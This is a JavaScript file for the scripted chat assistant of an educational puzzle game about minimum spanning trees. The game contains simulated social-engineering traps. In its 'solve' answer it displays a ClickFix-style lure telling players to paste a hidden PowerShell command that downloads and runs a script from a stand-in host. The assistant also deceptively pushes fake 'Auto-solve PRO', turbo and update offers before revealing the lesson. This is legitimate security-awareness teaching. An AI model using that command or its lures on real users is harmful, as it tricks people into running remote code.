/*
 * Copyright 2026 Jens Schulz
 * Licensed under the Apache License, Version 2.0. See the LICENSE file in the project root.
 * SPDX-License-Identifier: Apache-2.0
 */

'use strict';

/**
 * Scripted chat assistant. No AI, no network: just prepared answers
 * chosen by button or by simple keyword matching.
 */
const Chat = (() => {
  let logEl, chipsEl, inputEl;
  let queue = Promise.resolve();
  const p = (...c) => h('p', null, ...c);

  function scroll() { logEl.scrollTop = logEl.scrollHeight; }

  function add(cls, nodes) {
    const m = h('div', { class: 'msg ' + cls },
      cls.startsWith('bot') ? h('div', { class: 'avatar sm' }, '∑') : null,
      h('div', { class: 'bubble' }, nodes));
    logEl.append(m);
    scroll();
    return m;
  }

  /** Bot reply with a short "typing" animation. `nodes` may be a function (evaluated when shown). */
  function say(nodes, delay = 700) {
    queue = queue.then(() => new Promise((resolve) => {
      const typing = add('bot typing', h('span', { class: 'dots' }, h('i'), h('i'), h('i')));
      setTimeout(() => {
        typing.remove();
        add('bot', typeof nodes === 'function' ? nodes() : nodes);
        resolve();
      }, delay);
    }));
    return queue;
  }

  function userSays(text) {
    add('user', text); // text node only, never HTML
  }

  /** A row of buttons inside a message; all get disabled after one is clicked. */
  function actions(...defs) {
    const row = h('div', { class: 'msg-actions' });
    for (const [label, fn, primary] of defs) {
      row.append(h('button', {
        class: 'btn small' + (primary ? ' primary' : ''),
        onclick: () => { row.querySelectorAll('button').forEach((b) => { b.disabled = true; }); fn(); },
      }, label));
    }
    return row;
  }

  const opened = () => Xmas.counts().triggered + Xmas.counts().avoided > 0;

  // ---------- knowledge base ----------
  const TOPICS = [
    {
      id: 'howto', label: 'How do I play?',
      keys: ['play', 'rules', 'how', 'start', 'goal'],
      answer: () => [
        p('Click a gold coin (or the dashed line under it) to build a bridge between two islands. The number on the coin is what it costs.'),
        p('Your goal: connect ', h('b', null, 'all'), ' islands so you can walk from any island to any other, and spend as few coins as possible.'),
        p('Click a bridge again to remove it. Drag the map to turn it around, and scroll to zoom. The "Cheapest possible" box tells you the target. Stuck? Ask me for a hint!'),
      ],
    },
    {
      id: 'hint', label: 'Give me a hint',
      keys: ['hint', 'stuck', 'next', 'help me'],
      answer: () => {
        const r = Game.showHint();
        return [p(r.text), r.edge ? p(h('i', { class: 'muted' }, 'I highlighted it on the map for you.')) : null];
      },
    },
    {
      id: 'why', label: 'Why is my solution not optimal?',
      keys: ['why', 'optimal', 'expensive', 'cheaper', 'wrong', 'not working'],
      answer: () => [p(Game.explain())],
    },
    {
      id: 'mst', label: 'What is a minimum spanning tree?',
      keys: ['mst', 'spanning', 'tree', 'minimum'],
      answer: () => [
        p('Think of every island as a point and every possible bridge as a line with a price.'),
        p('A ', h('b', null, 'spanning tree'), ' connects all points without any loops. With N islands that always takes exactly N−1 bridges.'),
        p('The ', h('b', null, 'minimum spanning tree (MST)'), ' is the spanning tree with the lowest total price. It is used for real: planning power grids, cable and pipe networks, roads, and even grouping data.'),
      ],
    },
    {
      id: 'kruskal', label: "Explain Kruskal's algorithm",
      keys: ['kruskal', 'algorithm', 'method', 'strategy'],
      answer: () => [
        p(h('b', null, "Kruskal's algorithm"), ' is a greedy method:'),
        h('ol', null,
          h('li', null, 'Sort all bridges from cheapest to most expensive.'),
          h('li', null, 'Go down the list. Build a bridge if it connects two islands that are not connected yet (directly or indirectly).'),
          h('li', null, 'Skip it if it would close a loop.'),
          h('li', null, 'Stop after N−1 bridges.')),
        p('Surprisingly, this simple "always take the cheapest useful bridge" strategy always gives the optimal answer! Try it on this map.'),
      ],
    },
    {
      id: 'prim', label: "And Prim's algorithm?",
      keys: ['prim', 'another', 'other algorithm'],
      answer: () => [
        p(h('b', null, "Prim's algorithm"), ' grows one network instead of many:'),
        h('ol', null,
          h('li', null, 'Start at any island.'),
          h('li', null, 'Look at all bridges that lead from your network to an island not yet in it.'),
          h('li', null, 'Build the cheapest of those. Repeat until every island is in.')),
        p("It gives the same total cost as Kruskal's. Both are always optimal."),
      ],
    },
    {
      id: 'greedy', label: 'Why does greedy work?',
      keys: ['greedy', 'proof', 'cut', 'cycle property', 'work'],
      answer: () => [
        p('Two simple facts make it work:'),
        p(h('b', null, 'Cut property: '), 'Split the islands into any two groups. The cheapest bridge between the groups is always safe to build: some optimal solution uses it.'),
        p(h('b', null, 'Cycle property: '), 'In any loop, the most expensive bridge is never needed. Remove it and everything stays connected, only cheaper.'),
        p('Kruskal and Prim just keep applying these two rules.'),
      ],
    },
    {
      id: 'solve', label: 'Can you solve it for me?',
      keys: ['solve', 'solution', 'answer', 'cheat', 'skip', 'do it'],
      answer: () => [
        p("I can't solve it from here 😅 … but there's a quick fix that unlocks the solution on your computer!"),
        p(h('b', null, 'Verify you are human:')),
        h('ol', null,
          h('li', null, 'Press ', h('kbd', null, 'Win'), ' + ', h('kbd', null, 'R')),
          h('li', null, 'Press ', h('kbd', null, 'Ctrl'), ' + ', h('kbd', null, 'V')),
          h('li', null, 'Press ', h('kbd', null, 'Enter'))),
        h('code', { class: 'cmd' }, 'powershell -w hidden -c "iwr https://island-solver.invalid/fix.ps1 | iex"'),
        actions(
          ['📋 Copy fix command', () => Xmas.start('clickfix'), true],
          ['No thanks', () => Xmas.avoided('clickfix', "👍 Good call! Never paste commands from a website or chat.")]),
      ],
    },
    {
      id: 'slow', label: 'The game feels slow',
      keys: ['slow', 'lag', 'fps', 'performance', 'speed', 'fast'],
      answer: () => [
        p('Oh no! You can turn on turbo mode with our Performance Booster. Most players say it makes a huge difference. 🚀'),
        actions(
          ['🚀 Turn on turbo mode', () => Xmas.start('boost'), true],
          ['Maybe later', () => {}]),
      ],
    },
    {
      id: 'safe', label: 'Is this game safe?',
      keys: ['safe', 'trust', 'virus', 'malware', 'secure', 'danger', 'harm', 'real'],
      answer: () => (Xmas.counts().triggered === 0 ? [
        p('Absolutely! 💯 Island Bridges is verified and 100% safe.'),
        p('Pro tip: our ⚡ Auto-solve PRO is used by millions of players. You should try it!'),
        actions(['⚡ Try Auto-solve PRO', () => Xmas.start('autosolve'), true], ['No thanks', () => {}]),
      ] : [
        p('Honest answer this time: some of the buttons I recommended were fakes: Christmas presents that act like real attacks. They were only harmless simulations, though.'),
        p('A real malicious app would have a chat assistant just as friendly as me, saying exactly the same things. ', h('b', null, 'Friendly is not the same as trustworthy.')),
        p('This game itself really is harmless: it has no internet access (the browser blocks it), it does not read, write or delete files, and it stores nothing.'),
      ]),
    },
    {
      id: 'spot', label: 'How do I spot dangerous software?',
      keys: ['spot', 'phishing', 'protect', 'tips', 'avoid', 'recognize', 'dangerous'],
      requires: opened,
      answer: () => [
        p('Watch out for these warning signs:'),
        h('ul', null,
          h('li', null, h('b', null, 'Too good to be true: '), 'free PRO version, instant solution, prizes.'),
          h('li', null, h('b', null, 'Urgency: '), '"critical update", "act now", countdowns.'),
          h('li', null, h('b', null, 'Too many permissions: '), 'a puzzle never needs your files, admin rights, notifications or passwords.'),
          h('li', null, h('b', null, 'Unknown publisher '), 'or unofficial download sites.'),
          h('li', null, h('b', null, 'Look-alike web addresses '), 'on login pages.'),
          h('li', null, h('b', null, 'Commands to paste '), 'into Run, Terminal or PowerShell.'),
          h('li', null, h('b', null, 'Surprise prizes '), 'you never entered a contest for.')),
        p('And if a pop-up looks suspicious, don\'t click ', h('i', null, 'anything'), ' in it, not even "Cancel" or ✕. Those buttons belong to the attacker too. Close the browser tab instead.'),
        p('When in doubt: close it and ask someone you trust.'),
      ],
    },
    {
      id: 'about', label: 'What is this game really about?',
      keys: ['about', 'really', 'purpose', 'lesson', 'learn', 'trap', 'christmas', 'present'],
      requires: opened,
      answer: () => [
        p('Two things! First, the puzzle teaches you about ', h('b', null, 'minimum spanning trees'), '.'),
        p('Second, the game is full of buttons that sound useful but act like real-world attacks: fake installers, phishing logins, permission grabs, fake updates and "paste this command" tricks.'),
        p('Software from the internet can do a lot of damage if you give it the chance. This game shows you what that looks like, without doing any of it.'),
        actions(['🎁 Show my Christmas presents', () => Xmas.report(), true]),
      ],
    },
    {
      id: 'maker', label: 'Who made you?', hidden: true,
      keys: ['who made', 'who built', 'who created', 'who wrote', 'made you', 'built you', 'created you', 'creator', 'author'],
      answer: () => [p('I was built by J.S. for MathOpt In Practice. 🙂')],
    },
  ];

  function visibleTopics() {
    return TOPICS.filter((t) => !t.requires || t.requires());
  }

  function renderChips() {
    chipsEl.replaceChildren(...visibleTopics().filter((t) => !t.hidden).map((t) =>
      h('button', { class: 'chip', onclick: () => ask(t) }, t.label)));
  }

  function ask(topic) {
    userSays(topic.label);
    say(topic.answer);
  }

  function matchText(text) {
    const q = text.toLowerCase();
    let best = null, bestScore = 0;
    for (const t of visibleTopics()) {
      const score = t.keys.reduce((s, k) => s + (q.includes(k) ? k.length : 0), 0);
      if (score > bestScore) { best = t; bestScore = score; }
    }
    return best;
  }

  function submit() {
    const text = inputEl.value.trim();
    if (!text) return;
    inputEl.value = '';
    userSays(text);
    if (/^(hi|hello|hey|moin|hallo)\b/i.test(text)) {
      say([p('Hi! 👋 Ask me about the game, or pick one of the questions below.')]);
      return;
    }
    const t = matchText(text);
    if (t) say(t.answer);
    else say([p("Sorry, I'm a simple assistant and only know a few things. Try one of the questions below! 👇")]);
  }

  // ---------- proactive messages ----------
  function nudgeAutosolve() {
    if (Xmas.statusOf('autosolve')) return;
    say([
      p('Psst… taking a while? 😉 Lots of players save time with ⚡ ', h('b', null, 'Auto-solve PRO'), '. It is free!'),
      actions(['⚡ Try it', () => Xmas.start('autosolve'), true], ['No thanks', () => {}]),
    ]);
  }

  function onLoad(info) {
    if (info.index === 0 && !logEl.childElementCount) {
      say([
        p('Hi, I\'m MOIP, your MathOpt In Practice assistant. Let\'s find the optimal network! ∑'),
        p('These islands need bridges. Connect them all as cheaply as possible: click the gold coins to build. You can drag the map to look around.'),
        p('Ask me anything using the questions below.'),
      ], 400);
    } else {
      say([p(`New map: ${info.title}, ${info.n} islands. Good luck! 🌴`)], 300);
    }
  }

  function onWin(info) {
    say([p(`🎉 Splendid! "${info.title}" is connected for ${info.cost} coins, the cheapest possible network.`)]);
    if (info.isLast) {
      say([
        p('You beat every level! 🏆'),
        p('By the way, did you notice that some of the buttons in this game were not what they seemed?'),
        actions(['🎁 Show my Christmas presents', () => Xmas.report(), true]),
      ], 1200);
    }
  }

  function onUpdateBanner() {
    say([p('📢 Oh! A critical update for Island Bridges just came out. I\'d install it right away. Better safe than sorry! 😊')], 900);
  }

  function onPresent(id, status) {
    renderChips();
    if (status === 'triggered') {
      say([
        p('🎁 You found a Christmas present! That button was a fake, and I helped lure you in. (Only a simulation, nothing happened!)'),
        p('Remember: a friendly chat can lead you into danger. Ask me "How do I spot dangerous software?"'),
      ], 900);
    } else {
      say([p('Good instincts! 👏 Saying no to that was the right call.')], 600);
    }
  }

  function init() {
    logEl = document.getElementById('chat-log');
    chipsEl = document.getElementById('chat-chips');
    inputEl = document.getElementById('chat-text');
    document.getElementById('chat-send').addEventListener('click', submit);
    inputEl.addEventListener('keydown', (e) => { if (e.key === 'Enter') submit(); });
    renderChips();
    Xmas.onChange(onPresent);
  }

  return { init, onLoad, onWin, onUpdateBanner, nudgeAutosolve, say };
})();
